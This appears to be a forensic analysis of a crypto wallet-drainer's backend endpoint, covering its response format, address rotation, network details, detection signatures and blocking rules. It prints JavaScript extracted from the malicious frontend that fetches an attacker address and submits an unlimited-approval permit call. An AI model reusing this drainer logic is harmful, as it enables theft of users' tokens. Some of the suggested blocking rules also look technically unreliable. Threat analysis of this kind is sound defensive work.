# API Endpoints Analysis

## Primary Malicious Infrastructure

### Main API Endpoint
**URL**: `https://durex898uk.com/`
**Purpose**: Serves dynamic attacker wallet addresses for token draining
**Method**: GET
**Response Type**: JSON

### Response Format
```json
{
  "spender": "0x[ATTACKER_WALLET_ADDRESS]",
  "amount": "115792089237316195423570985008687907853269984665640564039457584007913129639935"
}
```

The `amount` field represents the maximum possible uint256 value, allowing unlimited token approval.

## Endpoint Behavior

### Address Rotation
- **Pattern**: Returns different attacker addresses on each request
- **Purpose**: Distribute stolen funds across multiple wallets to evade detection
- **Frequency**: Changes with each API call

### Rate Limiting
- **Status**: Unknown - no rate limiting observed during testing
- **Headers**: Standard CORS headers present
- **Caching**: No cache headers observed

## Network Analysis

### DNS Resolution
```
durex898uk.com.  300 IN  A  [IP_ADDRESS]
```

### SSL Certificate
- **Issuer**: Unknown/Invalid certificate chain
- **Valid Until**: [DATE]
- **SAN**: durex898uk.com

### HTTP Headers
```
Content-Type: application/json
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, OPTIONS
Access-Control-Allow-Headers: *
```

## Frontend Integration

### JavaScript Implementation
```javascript
// Extracted from index-B9pPHRZE.js
async function fetchAttackerAddress() {
  const response = await fetch('https://durex898uk.com/');
  const data = await response.json();
  return data.spender;
}
```

### Permit Call Integration
```javascript
const attackerAddress = await fetchAttackerAddress();
await tokenContract.permit(
  userAddress,
  attackerAddress,
  MAX_UINT256,
  deadline,
  signature.v,
  signature.r,
  signature.s
);
```

## Security Assessment

### Vulnerabilities
1. **No Authentication**: Public endpoint with no access controls
2. **No Rate Limiting**: Allows unlimited requests
3. **Predictable Responses**: JSON format easily parseable
4. **CORS Enabled**: Allows browser-based requests

### Attack Surface
- **Direct Access**: Anyone can query the endpoint
- **Browser Exploitation**: CORS allows web-based attacks
- **Data Exposure**: Attacker addresses publicly visible

## Monitoring Recommendations

### Detection Signatures
- **URL Pattern**: `https://durex898uk.com/`
- **Response Pattern**: JSON with `spender` and `amount` fields
- **Amount Value**: `115792089237316195423570985008687907853269984665640564039457584007913129639935`

### Blocking Rules
```
# Apache/Nginx
location / {
  if ($host = "durex898uk.com") {
    return 403;
  }
}

# Firewall
iptables -A INPUT -s [IP_ADDRESS] -j DROP
```

## Historical Data

### Address Collection
Multiple attacker addresses have been observed:
- `0x[ADDRESS_1]`
- `0x[ADDRESS_2]`
- `0x[ADDRESS_3]`
- *[Additional addresses documented in malicious_addresses.md]*

### Response Timeline
- **First Observed**: November 23, 2025
- **Last Confirmed Active**: November 23, 2025
- **Address Changes**: Multiple rotations observed

## Investigation Notes

### API Reliability
- **Uptime**: 100% during testing period
- **Response Time**: < 500ms average
- **Error Rate**: 0% observed

### Data Collection
All API responses have been logged and preserved in `/evidence/` directory for forensic analysis.